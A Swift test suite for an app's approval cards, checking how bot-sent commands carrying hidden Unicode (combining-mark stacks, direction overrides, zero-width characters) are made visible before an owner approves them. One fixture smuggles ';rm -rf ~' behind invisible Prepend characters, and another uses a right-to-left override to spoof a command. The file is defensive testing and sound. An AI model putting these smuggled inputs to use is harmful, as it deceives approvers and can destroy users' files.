        for text in ["cafe\u{301}", "vie\u{0323}\u{0302}t", "\u{1EA0}\u{0302}", hindi, thai, hangul, "\u{1F1EE}\u{1F1F9}", "\u{1F44D}\u{1F3FD}", "1\u{20E3}"] {
            XCTAssertEqual(CodeMarks.shown(text), text)
        }
        // A sequence with a joiner or a selector is as the hidden rule writes it on a code block (the joiner and the selector are written), and in prose as it is: the count adds nothing.
        let sequences: [(String, String)] = [
            (family, "\u{1F468}[U+200D]\u{1F469}[U+200D]\u{1F467}[U+200D]\u{1F466}"),
            ("\u{1F3F3}\u{FE0F}\u{200D}\u{1F308}", "\u{1F3F3}[U+FE0F][U+200D]\u{1F308}"),
            ("1\u{FE0F}\u{20E3}", "1[U+FE0F]\u{20E3}"),
        ]
        for (text, expected) in sequences {
            XCTAssertEqual(CodeMarks.shown(text), expected)
            XCTAssertEqual(CodeMarks.shownInProse(text), text)
        }
    }

    /// The reference for `shownInProse`: every Character of the text walked on its own, the scalars past the 30th after its first written one by one, but for a run of marks
    /// (the three of the pieces below), whose first scalar is written and the others counted, and the direction controls written.
    private func byCharacter(_ text: String) -> String {
        let combining: Set<UInt32> = [0x0301, 0x093E, 0xFE0F]
        var out = ""
        for character in text {
            var run = 0, inRun = false
            for (position, scalar) in character.unicodeScalars.enumerated() {
                let direction = (0x202A...0x202E).contains(scalar.value) || (0x2066...0x2069).contains(scalar.value)
                if position <= Self.stack {
                    out += direction ? String(format: "[U+%04X]", scalar.value) : String(scalar)
                } else if combining.contains(scalar.value), inRun {
                    run += 1
                } else {
                    if run > 0 { out += "[+\(run) more]"; run = 0 }
                    out += String(format: "[U+%04X]", scalar.value)
                    inRun = combining.contains(scalar.value)
                }
            }
            if run > 0 { out += "[+\(run) more]" }
        }
        return out
    }

    /// The marks are counted by Character, not by stretch of text: the cases where a Character holds an ASCII scalar or a CR LF, which a count that cut the text at ASCII
    /// would get wrong, and the empty and the plain text, which take no walk by Character.
    func testTheMarkCountIsOfTheCharacterWhateverItHolds() {
        XCTAssertEqual(CodeMarks.shownInProse(""), "")
        XCTAssertEqual(CodeMarks.shown(""), "")
        let plain = String(repeating: "ls -la /tmp && echo done\r\n", count: 100)
        XCTAssertEqual(CodeMarks.shown(plain), plain)
        // A Prepend (U+0600) joins what follows it, an ASCII letter included: 20 of them, a letter and 20 marks are one Character of 41 scalars, and the last 10 are written.
        let prepended = String(repeating: "\u{0600}", count: 20) + "a" + marks(20)
        XCTAssertEqual(prepended.count, 1)
        XCTAssertEqual(CodeMarks.shownInProse(prepended), String(repeating: "\u{0600}", count: 20) + "a" + marks(10) + "[U+0301][+9 more]")
        // The letter is the 32nd scalar here and is itself written, as any scalar past the limit; the letter after it starts a Character.
        let late = String(repeating: "\u{0600}", count: 31) + "ab"
        XCTAssertEqual(late.count, 2)
        XCTAssertEqual(CodeMarks.shownInProse(late), String(repeating: "\u{0600}", count: 31) + "[U+0061]b")
        // A long chain of pictographs joined by ZWJ is one Character.
        let chain = String(repeating: "\u{00A9}\u{200D}", count: 20)
        XCTAssertEqual(chain.count, 1)
        XCTAssertEqual(CodeMarks.shownInProse(chain), String(repeating: "\u{00A9}\u{200D}", count: 15) + "\u{00A9}" + String(repeating: "[U+200D][U+00A9]", count: 4) + "[U+200D]", "a joiner and a pictograph are no marks: each is written")
        // CR LF is one Character of two scalars, and a line end ends the Character before it.
        XCTAssertEqual(CodeMarks.shown("a\r\nb" + marks(31)), "a\r\nb" + marks(30) + "[U+0301]")
        XCTAssertEqual(CodeMarks.shown("\r\n" + marks(40)), "\r\n" + marks(31) + "[U+0301][+8 more]", "a line end is a Character of its own")
        // The same by pseudo-random texts of the pieces above, the length of a run of marks reaching 31, against the reference that walks every Character.
        let pieces = ["a", "b", " ", "\n", "\r\n", "\r", "\u{00E9}", "\u{0301}", "\u{200D}", "\u{1F468}", "\u{1F469}", "\u{1F1EE}", "\u{1F1F9}", "\u{0600}", "\u{093E}",
                      "\u{0915}", "\u{202E}", "\u{1100}", "\u{1161}", "\u{11A8}", "\u{00A9}", "\u{FE0F}", "\u{4E00}"]
        var state: UInt64 = 0x2545F4914F6CDD1D
        func next(_ bound: Int) -> Int {
            state = state &* 6364136223846793005 &+ 1442695040888963407
            return Int(state >> 33) % bound
        }
        for _ in 0..<2_000 {
            var text = ""
            for _ in 0..<(1 + next(12)) {
                text += String(repeating: pieces[next(pieces.count)], count: next(3) == 0 ? 1 + next(40) : 1)
            }
            XCTAssertEqual(CodeMarks.shownInProse(text), byCharacter(text), "U+" + text.unicodeScalars.map { String($0.value, radix: 16) }.joined(separator: " U+"))
        }
    }

    /// One Character with thousands of combining marks is drawn as 30 of them, a marker and a count: it is short, so it does not fold and nothing of it is cut (#297; it
    /// was a marker for each one, folded and cut at the limit).
    func testAStackOfThousandsOfMarksIsOneCountAndNothingIsCut() throws {
        let stacked = "b" + marks(3_000)
        XCTAssertEqual(stacked.count, 1, "one Character, which the cut used to count as one")
        let (card, _, _) = makeCard(bash(["command": stacked]))
        XCTAssertFalse(card.commandFolds)
        let written = "b" + marks(Self.stack) + "[U+0301][+2969 more]"
        XCTAssertEqual(card.shownCommand, written)
        // The other fields of a command's input, a file's content and a plan are marked the same way.
        let (rest, _, _) = makeCard(bash(["command": "ls", "stdin": stacked]))
        XCTAssertEqual(try XCTUnwrap(rest.otherInput).text.contains(written), true)
        XCTAssertFalse(try XCTUnwrap(rest.otherInput).cut)
        var edit = permission
        edit["input"] = ["file_path": "a.md", "content": stacked]
        let content = try XCTUnwrap(makeCard(edit).0.shownText)
        XCTAssertEqual(content.text.contains(written), true)
        XCTAssertFalse(content.cut)
        // A command of ordinary accents is drawn as it is.
        let (accents, _, _) = makeCard(bash(["command": "echo cafe\u{301} ch\u{1EC7}"]))
        XCTAssertEqual(accents.shownCommand, "echo cafe\u{301} ch\u{1EC7}")
        XCTAssertFalse(accents.commandFolds)
        // The subject, the line an ended approval keeps, is written the same way.
        XCTAssertTrue(try XCTUnwrap(makeCard(bash(["command": "b" + marks(Self.stack + 1)])).0.subject).hasSuffix("[U+0301]"))
    }

    // MARK: the count past the limit (#297)

    /// One Character of 100,000 marks is not written one by one: 30 drawn, the first one past them as a marker, and the rest as one count. It was about 800,000 characters
    /// on one line (a 1.5 s block of the main thread in a code block, measured 2026-12-03).
    func testTheMarksPastTheLimitOfOneCharacterAreWrittenAsOneCount() {
        let stacked = "e" + marks(100_000)
        let expected = "e" + marks(Self.stack) + "[U+0301][+99969 more]"
        XCTAssertEqual(CodeMarks.shown(stacked), expected)
        XCTAssertEqual(CodeMarks.shownInProse(stacked), expected, "in prose too")
        XCTAssertLessThan(CodeMarks.shown(stacked).count, 100)
        // The first one past the limit is written as it was, and one more is a count of one; none more adds nothing.
        XCTAssertEqual(CodeMarks.shown("b" + marks(Self.stack + 1)), "b" + marks(Self.stack) + "[U+0301]")
        XCTAssertEqual(CodeMarks.shown("b" + marks(Self.stack + 2)), "b" + marks(Self.stack) + "[U+0301][+1 more]")
        XCTAssertEqual(CodeMarks.shown("b" + marks(Self.stack + 11)), "b" + marks(Self.stack) + "[U+0301][+10 more]")
        // The count is a decimal number with no separator, and is not drawn into a Character with the text after it.
        XCTAssertEqual(CodeMarks.shown("b" + marks(Self.stack + 1_001) + "c"), "b" + marks(Self.stack) + "[U+0301][+1000 more]c")
    }

    /// Past the limit only a run of combining marks collapses: a hidden scalar there is written as its own number, as it was before #297, and ends the run, so the marks after it
    /// start a new one with its own marker and count. In prose the combining grapheme joiner is not hidden: it is a mark like any other.
    func testAHiddenScalarPastTheLimitIsWrittenAndEndsTheRun() {
        // A combining grapheme joiner (U+034F) is hidden by the code rule and extends the Character.
        XCTAssertEqual(CodeMarks.shown("b" + marks(Self.stack + 1) + "\u{034F}" + marks(3)), "b" + marks(Self.stack) + "[U+0301][U+034F][U+0301][+2 more]")
        XCTAssertEqual(CodeMarks.shownInProse("b" + marks(Self.stack + 1) + "\u{034F}" + marks(3)), "b" + marks(Self.stack) + "[U+0301][+4 more]", "not hidden in prose: one run of five")
        XCTAssertEqual(CodeMarks.shown("b" + marks(Self.stack + 1) + "\u{034F}"), "b" + marks(Self.stack) + "[U+0301][U+034F]")
        XCTAssertEqual(CodeMarks.shown("b" + marks(Self.stack - 1) + "\u{034F}" + marks(40)), "b" + marks(Self.stack - 1) + "[U+034F][U+0301][+39 more]", "a hidden scalar before it is written")
        // The first scalar past the limit is written whatever it is: a hidden one as its own number, and the marks after it are a run of their own.
        XCTAssertEqual(CodeMarks.shown("b" + marks(Self.stack) + "\u{034F}" + marks(2)), "b" + marks(Self.stack) + "[U+034F][U+0301][+1 more]")
    }

    /// A run of marks is ended by any scalar that is not one: a joiner, a base, an emoji. The marks after it have their own first marker and count.
    func testMarksANonMarkAndMarksPastTheLimitAreTwoCounts() {
        let text = "b" + marks(Self.stack + 5) + "\u{200D}" + marks(5)
        let expected = "b" + marks(Self.stack) + "[U+0301][+4 more][U+200D][U+0301][+4 more]"
        XCTAssertEqual(CodeMarks.shown(text), expected)
        XCTAssertEqual(CodeMarks.shownInProse(text), expected)
        // The run restarts after a joiner past the limit too, in a Character that starts with a Prepend.
        let late = "\u{0600}" + marks(Self.stack) + "\u{0301}\u{0301}\u{200D}" + marks(3)
        XCTAssertEqual(CodeMarks.shownInProse(late), "\u{0600}" + marks(Self.stack) + "[U+0301][+1 more][U+200D][U+0301][+2 more]")
    }

    /// Marks of different kinds are all combining marks (here nonspacing, spacing and enclosing), so one run: an alternating stack of 100,000 still collapses.
    func testAStackOfAlternatingMarksIsOneCount() {
        let stacked = "e" + String(repeating: "\u{0301}\u{0302}", count: 50_000)
        let expected = "e" + String(repeating: "\u{0301}\u{0302}", count: 15) + "[U+0301][+99969 more]"
        XCTAssertEqual(CodeMarks.shown(stacked), expected)
        XCTAssertEqual(CodeMarks.shownInProse("e" + marks(Self.stack) + "\u{093E}\u{20DD}\u{0301}"), "e" + marks(Self.stack) + "[U+093E][+2 more]")
    }

    /// The input of the reviews of #297: a Character of 32 Prepend scalars joins the `;` that follows, which was the 33rd scalar and so counted instead of written. What a card draws
    /// shows every scalar that is not a combining mark, the show-all text too. The Prepend scalars themselves stay one marker each: accepted, a Character of many of them is as long
    /// as it was before #297.
    func testAScalarThatIsNoMarkPastTheLimitIsWrittenOnACard() throws {
        let prepends = String(repeating: "\u{0600}", count: 32)
        let (card, _, _) = makeCard(bash(["command": "cat a" + prepends + ";rm -rf ~"]))
        let expected = "cat a" + String(repeating: "[U+0600]", count: 32) + "[U+003B]rm -rf ~"
        XCTAssertEqual(card.shownCommand, expected)
        XCTAssertTrue(card.commandFolds, "the markers are drawn, and they are past two lines")
        card.showAll = true
        XCTAssertEqual(card.shownCommand, expected, "the show-all text too")
        XCTAssertEqual(CodeMarks.shownInProse(prepends + "\u{0600}\u{0600}r"), String(repeating: "\u{0600}", count: 31) + "[U+0600][U+0600][U+0600][U+0072]", "past the 31st of a Prepend Character every scalar is written")
    }

    /// The count restarts with each Character: two Characters over the limit have one count each, and a text around them is untouched.
    func testTwoCharactersOverTheLimitHaveOneCountEach() {
        let text = "x b" + marks(Self.stack + 10) + " c" + marks(Self.stack + 5) + " d"
        XCTAssertEqual(CodeMarks.shown(text), "x b" + marks(Self.stack) + "[U+0301][+9 more] c" + marks(Self.stack) + "[U+0301][+4 more] d")
        XCTAssertEqual(CodeMarks.shownInProse(text), CodeMarks.shown(text))
    }

    /// The marked text of several pieces: the run of marks past the limit is of the Characters of the pieces joined, its count written once after its first scalar, in the piece that holds
    /// it, so each piece's text is whole and the pieces joined are the single string's. The scalars of the run in the pieces after it are written as nothing.
    func testTheCountOfAnExcessAcrossPiecesIsWrittenInThePieceOfItsFirstScalar() {
        let stacked = "e" + marks(Self.stack + 12)
        let single = CodeMarks.shown(stacked + " end")
        XCTAssertEqual(single, "e" + marks(Self.stack) + "[U+0301][+11 more] end")
        // The excess starts in the first piece and goes on in the second.
        var out = CodeMarks.marked([("e" + marks(Self.stack + 3), .code), (marks(9) + " end", .code)])
        XCTAssertEqual(out, ["e" + marks(Self.stack) + "[U+0301][+11 more]", " end"])
        XCTAssertEqual(out.joined(), single)
        // The first scalar past the limit is the first of the second piece.
        out = CodeMarks.marked([("e" + marks(Self.stack), .code), (marks(12) + " end", .code)])
        XCTAssertEqual(out, ["e" + marks(Self.stack), "[U+0301][+11 more] end"])
        XCTAssertEqual(out.joined(), single)
        // It crosses three pieces with other rules: a hidden scalar of a code piece past the limit is written and ends the run, so the marks after it have a marker and a count of their own.
        out = CodeMarks.marked([("e" + marks(Self.stack + 1), .prose), ("\u{034F}", .code), (marks(10) + "\u{202E}", .prose)])
        XCTAssertEqual(out, ["e" + marks(Self.stack) + "[U+0301]", "[U+034F]", "[U+0301][+9 more][U+202E]"], "U+202E is a control: it ends the Character, and its piece writes it by its own rule")
        // The same pieces under one rule are one run, and a piece holding nothing else of it writes nothing.
        out = CodeMarks.marked([("e" + marks(Self.stack + 1), .prose), ("\u{034F}", .prose), (marks(10), .prose)])
        XCTAssertEqual(out, ["e" + marks(Self.stack) + "[U+0301][+11 more]", "", ""])
    }

    /// The cut at the limit of a folded command never falls inside the count's `[+N more]`, as it never falls inside a `[U+XXXX]`.
    func testTheCutAtTheLimitDoesNotSplitACount() throws {
        func whole(_ text: String) -> Bool {
            var open = false
            for scalar in text.unicodeScalars {
                if scalar == "[" { open = true } else if scalar == "]" { open = false }
            }
            return !open
        }
        // From a lead of 3,979 to 3,990 characters the limit of 4,000 falls inside the count (the Character is one, the marker 8 characters, the count 13); below it the text is within the limit.
        for lead in 3_970...3_990 {
            let (card, _, _) = makeCard(bash(["command": String(repeating: "x", count: lead) + "e" + marks(100_000)]))
            XCTAssertTrue(card.commandFolds)
            let shown = try XCTUnwrap(card.shownCommand)
            XCTAssertTrue(whole(shown), "lead \(lead)")
            XCTAssertLessThanOrEqual(shown.count, RequestCardModel.limit)
        }
        let (card, _, _) = makeCard(bash(["command": String(repeating: "x", count: 3_900) + "e" + marks(100_000)]))
        card.showAll = true
        XCTAssertTrue(try XCTUnwrap(card.shownCommand).hasSuffix("[U+0301][+99969 more]"), "whole once opened")
    }

    /// A cut that would fall inside or right before the `[+N more]` is made before the `[U+XXXX]` that precedes it: the pair is dropped whole, so no marker is left with its count cut off.
    func testTheCutKeepsAMarkerAndItsCountTogether() throws {
        let (card, _, _) = makeCard(bash(["command": String(repeating: "x", count: 3_985) + "e" + marks(100_000)]))
        let shown = try XCTUnwrap(card.shownCommand)
        XCTAssertTrue(card.commandFolds)
        XCTAssertEqual(shown, String(repeating: "x", count: 3_985) + "e" + marks(Self.stack), "the marker and its count are both dropped")
        // From 3,979 to 3,999 of lead the limit falls inside the count, inside the marker or right before it (below 3,979 the text is within the limit): no text ends on a marker or on a count's start.
        for lead in 3_979...3_999 {
            let (each, _, _) = makeCard(bash(["command": String(repeating: "x", count: lead) + "e" + marks(100_000)]))
            let text = try XCTUnwrap(each.shownCommand)
            let ends = Array(text.unicodeScalars.suffix(10))
            XCTAssertFalse(String(String.UnicodeScalarView(ends)).contains("[U+0301]"), "lead \(lead)")
            XCTAssertFalse(String(String.UnicodeScalarView(ends)).contains("[+"), "lead \(lead)")
            XCTAssertLessThanOrEqual(text.count, RequestCardModel.limit)
        }
    }

    /// The line an ended card keeps cuts a stack to its ends and marks each: the head and the tail of 600,000 marks are 2,000 marks each, written as 30, a marker and a count
    /// each, so the line is about 100 characters.
    func testTheSubjectOfAnEndedCardOfAHugeStackIsShort() throws {
        let subject = try XCTUnwrap(makeCard(bash(["command": "b" + marks(600_000)])).0.subject)
        XCTAssertEqual(subject, "b" + marks(Self.stack) + "[U+0301][+1968 more]" + "\u{2026}" + marks(Self.stack + 1) + "[U+0301][+1968 more]")
        XCTAssertLessThan(subject.count, 200)
    }

    /// The words of a card are prose, which marks only the direction controls, and a stack of more than 30 scalars on one Character as the code does: a description, a
    /// title, a question or an option of a bot is as able to carry one as a command is. The prose of a thread's rows has the same limit (#280).
    func testTheWordsOfACardWriteAStackAfterThe30th() {
        XCTAssertEqual(CodeMarks.shownInProse("b" + marks(Self.stack + 2)), "b" + marks(Self.stack) + "[U+0301][+1 more]")
        XCTAssertEqual(CodeMarks.shownInProse("a" + String(repeating: marks(Self.stack) + "\u{20DD}", count: 3)), written("a", String(repeating: marks(Self.stack) + "\u{20DD}", count: 3)))
        XCTAssertEqual(CodeMarks.shownInProse("a\u{202E}b"), "a[U+202E]b", "the direction controls are written as in any prose")
        for words in ["Keep it \u{2764}\u{FE0F}", "\u{1F468}\u{200D}\u{1F469}", "\u{645}\u{6CC}\u{200C}\u{62E}", "cafe\u{301} ch\u{1EC7}", "a\u{200E}b", "soft\u{AD}hyphen"] {
            XCTAssertEqual(CodeMarks.shownInProse(words), words)
        }
    }

    /// Every text the card draws as words goes through `shownInProse`: a view is not drawn by any suite here, so the call is read.
    func testTheCardViewDrawsItsWordsThroughTheStackLimit() throws {
        var app = URL(fileURLWithPath: #filePath)
        for _ in 0..<3 { app.deleteLastPathComponent() }
        let lines = try String(contentsOf: app.appendingPathComponent("Sources/Screens/RequestCardView.swift"), encoding: .utf8).components(separatedBy: "\n")
            .filter { !$0.trimmingCharacters(in: .whitespaces).hasPrefix("//") }
        XCTAssertGreaterThanOrEqual(lines.filter { $0.contains("shownInProse") }.count, 6, "the card's words are found")
        XCTAssertTrue(lines.contains { $0.contains("card.shownShell") }, "the `!command` card draws the command the model marked once")
        XCTAssertFalse(lines.contains { $0.contains("shown(command") || $0.contains("shown(folder") }, "and does not mark it again on each draw")
        // A raw `Text(verbatim:` draws what the model or the view already marked: a `CodeMarks.` call, a `card.shown*` value, the card's marked `subject` and
        // `heading` (a literal or the marked title), the effort picker's `Default` literal beside a `CodeMarks.` call, and `mono`'s `text`, which its callers take from the model.
        // Anything else (an option's label, a name) is unmarked.
        let marked = ["CodeMarks.", "$0 == SetupChoice.default ? \"Default\" : CodeMarks.", "card.shown", "card.subject ?? heading)", "heading)", "text)"]
        let raw = lines.flatMap { $0.components(separatedBy: "Text(verbatim: ").dropFirst() }
        XCTAssertGreaterThanOrEqual(raw.count, 8, "the card's Text(verbatim:) calls are found")
        for argument in raw {
            XCTAssertTrue(marked.contains { argument.hasPrefix($0) }, "Text(verbatim: \(argument.prefix(40))) draws a value that is not marked: use CodeMarks.shownInProse")
        }
    }

    /// The line an ended card keeps is bounded before it is marked: a command of 600,000 marks is not marked whole to be drawn on one truncated line. The cut keeps both
    /// ends (the first and the last `limit / 2` scalars around `…`), as the view truncates in the middle: the end of a command is what the owner must see.
    func testTheSubjectOfAnEndedCardIsBoundedBeforeItIsMarked() throws {
        let half = RequestCardModel.limit / 2
        let (huge, _, _) = makeCard(bash(["command": "b" + marks(600_000)]))
        let subject = try XCTUnwrap(huge.subject)
        XCTAssertLessThanOrEqual(subject.unicodeScalars.count, 8 * RequestCardModel.limit + 1, "marked from at most \(RequestCardModel.limit) scalars")
        XCTAssertTrue(subject.hasPrefix("b" + marks(Self.stack) + "[U+0301]"))
        // By scalar: the tail's first mark joins the `…` in one Character, which `components(separatedBy:)` would not find.
        XCTAssertEqual(subject.unicodeScalars.filter { $0 == "\u{2026}" }.count, 1, "a cut subject says so, once")
        // The end of a long command is kept: a heredoc of 10 KB followed by a command that is the point of it.
        let heredoc = "cat <<EOF\n" + String(repeating: "line of the document\n", count: 500) + "EOF\n && tail-command"
        XCTAssertGreaterThan(heredoc.unicodeScalars.count, 10_000)
        let kept = try XCTUnwrap(makeCard(bash(["command": heredoc])).0.subject)
        XCTAssertTrue(kept.hasPrefix("cat <<EOF\n"))
        XCTAssertTrue(kept.hasSuffix("&& tail-command"), "the end of the command stays")
        XCTAssertEqual(kept, String(heredoc.unicodeScalars.prefix(half)) + "\u{2026}" + String(heredoc.unicodeScalars.suffix(half)))
        // The limit itself is not cut; one past it is, and loses one scalar of the middle.
        let exactly = String(repeating: "x", count: RequestCardModel.limit)
        XCTAssertEqual(makeCard(bash(["command": exactly])).0.subject, exactly, "the limit itself is not cut")
        let past = String(repeating: "a", count: half) + "m" + String(repeating: "z", count: half)
        XCTAssertEqual(makeCard(bash(["command": past])).0.subject, String(repeating: "a", count: half) + "\u{2026}" + String(repeating: "z", count: half), "one past it is")
        // Emoji at the edges: each is one Character, so the cut keeps whole ones.
        let emoji = String(repeating: "\u{1F600}", count: RequestCardModel.limit + 1)
        XCTAssertEqual(makeCard(bash(["command": emoji])).0.subject, String(repeating: "\u{1F600}", count: half) + "\u{2026}" + String(repeating: "\u{1F600}", count: half))
        // A Character that straddles an edge is not split: a flag at the head's edge and a family at the tail's.
        let flag = "\u{1F1EE}\u{1F1F9}", family = "\u{1F468}\u{200D}\u{1F469}"
        let edge = String(repeating: "a", count: half - 1) + flag + String(repeating: "m", count: 100) + family + String(repeating: "z", count: half - 1)
        XCTAssertGreaterThan(edge.unicodeScalars.count, RequestCardModel.limit)
        XCTAssertEqual(makeCard(bash(["command": edge])).0.subject, String(repeating: "a", count: half - 1) + "\u{2026}" + String(repeating: "z", count: half - 1), "a flag and a family cut by the edge are left out whole")
    }

    /// The `!command` card's command and folder are written once, as the command of an approval is, and drawn whole: the owner approves all of what runs.
    func testAShellCommandIsMarkedOnceAndDrawnWhole() throws {
        let (card, _, _) = makeCard(["type": "shell", "command": "ls\u{202E}gp b" + marks(Self.stack + 1), "folder": "a\u{200B}b" + marks(Self.stack + 1)])
        let shown = try XCTUnwrap(card.shownShell)
        XCTAssertEqual(shown.command, "ls[U+202E]gp b" + marks(Self.stack) + "[U+0301]")
        XCTAssertEqual(shown.folder, "a[U+200B]b" + marks(Self.stack) + "[U+0301]")
        let long = String(repeating: "y", count: RequestCardModel.limit * 2)
        XCTAssertEqual(try XCTUnwrap(makeCard(["type": "shell", "command": long, "folder": "f"]).0.shownShell).command, long, "what runs is drawn whole")
        XCTAssertNil(makeCard(permission).0.shownShell)
    }

    /// A marker is `[U+` and the number in capitals with at least four digits, whatever the code point.
    func testAMarkerIsWrittenWithFourDigitsOrMore() {
        XCTAssertEqual(CodeMarks.shown("\u{0007}\u{00AD}\u{FEFF}\u{E0001}\u{E007F}\u{E0100}"), "[U+0007][U+00AD][U+FEFF][U+E0001][U+E007F][U+E0100]")
        XCTAssertEqual(CodeMarks.shown("a\u{0007}"), "a[U+0007]")
    }

    /// A hidden character inside the first `limit` characters of an input longer than the limit is marked, for both the plain input and the rest of a
    /// command's input.
    func testAHiddenCharacterInALongInputIsMarked() throws {
        let long = String(repeating: "y", count: 3_000) + "\u{200B}" + String(repeating: "z", count: 3_000)
        var edit = permission
        edit["input"] = ["file_path": "a.md", "content": long]
        let shown = try XCTUnwrap(makeCard(edit).0.shownText)
        XCTAssertTrue(shown.cut)
        XCTAssertTrue(shown.text.contains("[U+200B]"))
        XCTAssertFalse(shown.text.unicodeScalars.contains("\u{200B}"))
        let (card, _, _) = makeCard(bash(["command": "ls", "stdin": long]))
        let rest = try XCTUnwrap(card.otherInput)
        XCTAssertTrue(rest.cut)
        XCTAssertTrue(rest.text.contains("[U+200B]"))
        XCTAssertFalse(rest.text.unicodeScalars.contains("\u{200B}"))
    }

    // MARK: one reply, the keys

    func testOneReplyPerCard() async throws {
        let (card, c, s) = makeCard(permission)
        let first = card.primary()
        XCTAssertNotNil(first)
        XCTAssertNil(card.primary(), "a second click does nothing while the first is on its way")
        XCTAssertNil(card.secondary())
        await first?.value
        XCTAssertEqual(sent.count, 1)
        XCTAssertEqual(c.replyState(s.request), .sending, "bound to its outbox item")
        XCTAssertEqual(card.phase, .sending)
        XCTAssertNil(card.primary(), "still on its way")
        XCTAssertEqual(c.rows().count, 0, "the composer's rows draw prompts and texts, never a reply")
    }

    func testReturnAndEscapeAreTheFirstAndSecondButton() async throws {
        let (card, _, _) = makeCard(permission)
        XCTAssertTrue(card.escapePressed())
        await settle()
        let draft = try XCTUnwrap(sent.first?.1)
        XCTAssertEqual(object(draft.content)["answer"] as? NSDictionary, ["type": "permission", "allow": false])
        let (setup, _, _) = self.makeCard(try fixture("setup untouched").request)
        XCTAssertFalse(setup.escapePressed(), "setup has one button")
        XCTAssertEqual(sent.count, 1)
        let (question, _, _) = self.makeCard(try fixture("question single").request)
        XCTAssertFalse(question.returnPressed(), "Answer is not enabled yet")
        XCTAssertEqual(sent.count, 1)
        XCTAssertTrue(setup.returnPressed())
        XCTAssertFalse(setup.returnPressed(), "a card that sent its reply takes no more keys")
        await settle()
        let (wait, _, _) = self.makeCard(try fixture("terminal cancel").request)
        XCTAssertFalse(wait.returnPressed(), "Return goes ahead elsewhere: it never cancels a wait")
        XCTAssertTrue(wait.escapePressed(), "a wait's one button is Cancel, which Escape takes (#141)")
        await settle()
        XCTAssertEqual(sent.count, 3)
        XCTAssertEqual(object(try XCTUnwrap(sent.last?.1).content)["answer"] as? NSDictionary, ["type": "terminal", "go": false])
    }

    // MARK: after a reply

    private func reply(_ s: (thread: String, root: MessageRef, request: MessageRef), at: Int = 4) -> MessageRef {
        deliver(10, alice, ["answer": ["type": "permission", "allow": true]], at: at, to: mini, re: s.request)
    }

    func testTheBotsReasonIsDrawnAndTheControlsComeBack() async throws {
        outcome = .queued(name: Data(repeating: 4, count: 16)) // the outbox item is named as the message the reading gives back
        let (card, c, s) = makeCard(permission)
        await card.primary()?.value
        let r = reply(s)
        c.take(items: []) // the outbox lets the item go once it is read back
        XCTAssertEqual(card.phase, .ended(.replied), "read back, no verdict yet")
        deliver(5, mini, ["thread": "", "markdown": "The bot could not take this answer."], at: 5, re: r)
        XCTAssertEqual(card.phase, .asking(notes: ["The bot could not take this answer."]))
        XCTAssertEqual(card.controls?.primary.enabled, true)
        sent = []
        outcome = .queued(name: Data(repeating: 6, count: 16))
        await card.primary()?.value
        XCTAssertEqual(sent.count, 1, "the owner can answer again")
        XCTAssertEqual(card.phase, .sending, "and the old reason is not shown while the new reply is on its way")
    }

    func testAnEmptyVerdictAnswersTheCardAndTheStatusWinsOverAReason() async throws {
        let (card, _, s) = makeCard(permission)
        await card.primary()?.value
        let r = reply(s)
        deliver(5, mini, ["thread": "", "markdown": "No."], at: 5, re: r)
        deliver(11, mini, ["thread": s.thread, "withdrawn": true], at: 6, re: s.request)
        XCTAssertEqual(card.phase, .ended(.withdrawn), "a status other than open wins over a reason")
        deliver(5, mini, ["thread": "", "markdown": ""], at: 7, re: r)
        XCTAssertEqual(card.phase, .ended(.answered))
        XCTAssertNil(card.controls, "an ended card has no controls")
    }

    func testAnAnsweredCardSaysWhatWasAnswered() throws {
        // (fixture, words): the answers the bot takes, each read back as the owner's reply and taken with an empty kind 5.
        let cases: [(String, String)] = [
            ("permission allow", "Allowed"), ("permission deny", "Denied"), ("question single", "Answered: b; x"),
            ("question other and multi", "Answered: something else; x, y, and more"), ("question skip", "Skipped"), ("shell run", "Ran"),
            ("shell do not run", "Not run"), ("hold send", "Sent anyway"), ("hold do not send", "Not sent"), ("terminal go", "Sent here"),
            ("terminal cancel", "Not sent"), ("setup chosen", "Answered"),
        ]
        for (name, words) in cases {
            let f = try fixture(name)
            let (card, _, s) = makeCard(f.request)
            let r = deliver(10, alice, ["answer": f.answer], at: 4, to: mini, re: s.request)
            XCTAssertEqual(card.endedWords, words, "\(name): the reply on its way says it already")
            deliver(5, mini, ["thread": "", "markdown": ""], at: 5, re: r)
            XCTAssertEqual(card.phase, .ended(.answered), name)
            XCTAssertEqual(card.endedWords, words, name)
        }
    }

    func testAnEndedPermissionHasItsVerdictAndTheCommandItAsked() async throws {
        let bash: [String: Any] = ["type": "permission", "toolName": "Bash", "input": ["command": "mkdir deny-test"], "title": NSNull(), "description": NSNull(), "plan": NSNull()]
        for (allow, verdict) in [(true, true), (false, false)] {
            let (card, _, s) = makeCard(bash)
            XCTAssertNil(card.verdict, "a card that waits has none")
            XCTAssertEqual(card.subject, "mkdir deny-test")
            let r = deliver(10, alice, ["answer": ["type": "permission", "allow": allow]], at: 4, to: mini, re: s.request)
            deliver(5, mini, ["thread": "", "markdown": ""], at: 5, re: r)
            XCTAssertEqual(card.verdict, verdict)
        }
        let (edit, _, _) = makeCard(permission)
        XCTAssertEqual(edit.subject, "a.md", "the file when there is no command")
        let (terminal, _, _) = makeCard(["type": "terminal", "state": "open", "running": NSNull(), "command": "claude --resume 7f3a9c"])
        XCTAssertNil(terminal.verdict)
        XCTAssertNil(terminal.subject)
    }

    /// The card in a window, with the focus state the thread panel gives it.
    private struct FocusedCard: View {
        let card: RequestCardModel
        @FocusState var focus: MessageRef?
        var body: some View { RequestCardView(card: card, focus: $focus) }
    }

    /// `card` in a window, laid out. The caller closes the window.
    private func hosted(_ card: RequestCardModel) -> (host: NSView, window: NSWindow) {
        _ = NSApplication.shared
        _ = PardnerFonts.register()
        let host = NSHostingView(rootView: FocusedCard(card: card).frame(width: 400))
        host.frame = NSRect(x: 0, y: 0, width: 400, height: 300)
        let window = NSWindow(contentRect: host.frame, styleMask: [.titled], backing: .buffered, defer: false)
        window.isReleasedWhenClosed = false
        window.contentView = host
        window.orderFront(nil)
        host.layoutSubtreeIfNeeded()
        return (host, window)
    }

    /// The views under `view` that take the keyboard and are the card's own, the one the focus ring is drawn round: not a selectable text, which a command's text is.
    private func keyViews(in view: NSView) -> [NSView] {
        (view.acceptsFirstResponder && !(view is NSTextView) ? [view] : []) + view.subviews.flatMap(keyViews)
    }

    /// Runs the main loop until `done`, for at most 5 seconds: a hosted view draws a change of the model on a later turn.
    private func wait(_ message: String, until done: () -> Bool, file: StaticString = #filePath, line: UInt = #line) {
        let end = Date().addingTimeInterval(5)
        while !done() {
            if Date() >= end { return XCTFail("gave up after 5 s: \(message)", file: file, line: line) }
            RunLoop.main.run(until: Date().addingTimeInterval(0.01))
        }
    }

